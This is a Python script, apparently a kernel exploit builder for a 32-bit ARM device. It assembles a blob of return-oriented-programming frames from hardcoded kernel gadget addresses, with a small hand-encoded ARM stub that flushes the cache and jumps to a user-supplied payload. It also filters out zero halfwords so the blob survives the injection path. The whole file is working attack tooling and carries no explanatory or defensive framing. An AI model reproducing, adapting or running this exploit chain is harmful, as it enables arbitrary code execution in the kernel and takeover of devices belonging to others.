#!/usr/bin/env python3
# SPDX-License-Identifier: AGPL-3.0-only
# Build control blob for module-memory (writable/executable) layout with a
# small-range pre-stage flush gadget instead of the 8KB flush wrapper.
import argparse
import struct

DEST = 0xBE879AA0
CAVE = DEST + 0x28
STORE_FRAME = CAVE + 0x28
STAGE0 = DEST + 0x6C
FLUSH_FRAME = DEST + 0x84
FULL = DEST + 0x98
SAVE_IP = 0xBE879DC0
FAKE_SP = 0xBE879F80
SCRATCH = 0xBE879E00

LDM_IP = 0xC049E2BC
COPY_WINDOW = 0xC00FBC9C
MEMCPY = 0xC01EB8E0
SAVE_R1 = 0xC015654C
FLUSH_GADGET = 0xC0012690
COHERENT = 0xC001C368


def p32(x):
    return struct.pack("<I", x & 0xFFFFFFFF)


def words(*xs):
    return b"".join(p32(x) for x in xs)


def build(payload):
    if FULL + len(payload) > SAVE_IP:
        raise SystemExit(f"payload {len(payload)} bytes ends at {FULL+len(payload):#x}, past SAVE_IP {SAVE_IP:#x}")
    copy_len = FULL - DEST + len(payload)
    copy_len = (copy_len + 3) & ~3

    ldm = words(
        0x41414141,        # r2
        MEMCPY,            # r3
        copy_len,          # r4 -> r2
        0x42424242,        # r7
        0x43434343,        # r8
        0x44444444,        # r9
        0x45454545,        # sl
        FAKE_SP,           # sp
        0x46464646,        # lr
        COPY_WINDOW,       # pc
    )
    frame1 = words(
        0x47474747,        # r4
        0x48484848,        # r5
        SAVE_IP,           # r6 store target
        0x49494949,        # r7
        0x4A4A4A4A,        # r8
        0x4B4B4B4B,        # r9
        0x4C4C4C4C,        # sl
        STORE_FRAME + 28,  # fp -> save gadget frame (fp-0x1c = STORE_FRAME)
        FAKE_SP,           # sp
        SAVE_R1,           # pc
    )
    store_frame = words(
        STAGE0,            # r4: flush start (28 bytes)
        0x4D4D4D4D,        # r5
        0x4E4E4E4E,        # r6
        0x4F4F4F4F,        # r7
        0x50505050,        # fp
        FLUSH_FRAME,       # sp -> flush-gadget epilogue frame
        FLUSH_GADGET,      # pc: flush [r4,r4+28); ldm sp,{r4,r5,fp,sp,pc}
    )
    full_end = FULL + len(payload)
    stage0 = words(
        0xE1A00004,        # mov r0,r4 (FULL)
        0xE1A01005,        # mov r1,r5 (full_end)
        0xE59F3004,        # ldr r3,[pc,#4]
        0xE12FFF33,        # blx r3 (coherent(FULL,full_end))
        0xE1A0F004,        # mov pc,r4 (jump FULL)
        COHERENT,
    )
    flush_frame = words(
        FULL,
        full_end,
        0x50505050,
        FAKE_SP,
        STAGE0,
    )
    pad = b"\x51" * (FULL - DEST - (len(ldm) + len(frame1) + len(store_frame) + len(stage0) + len(flush_frame)))
    if len(pad) < 0:
        raise AssertionError("layout overlaps")
    out = ldm + frame1 + store_frame + stage0 + flush_frame + pad + payload
    out += b"A" * (copy_len - len(out))
    if len(out) != copy_len:
        raise AssertionError("blob length mismatch")
    return out


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--payload", required=True)
    ap.add_argument("--out", required=True)
    a = ap.parse_args()
    payload = open(a.payload, "rb").read()
    out = build(payload)
    zeros = [i for i in range(0, len(out), 2) if struct.unpack_from("<H", out, i)[0] == 0]
    allowed = {10}
    bad = [z for z in zeros if z not in allowed]
    if bad:
        raise SystemExit(f"unexpected zero halfwords: {[hex(x) for x in bad]}")
    open(a.out, "wb").write(out)
    print(f"wrote {a.out}: {len(out)} bytes; DEST={DEST:#x} CAVE={CAVE:#x} STORE={STORE_FRAME:#x} "
          f"STAGE0={STAGE0:#x} FLUSH={FLUSH_FRAME:#x} FULL={FULL:#x} SAVE_IP={SAVE_IP:#x} FAKE_SP={FAKE_SP:#x}")
    print("zero halfwords:", [hex(x) for x in zeros])


if __name__ == "__main__":
    main()
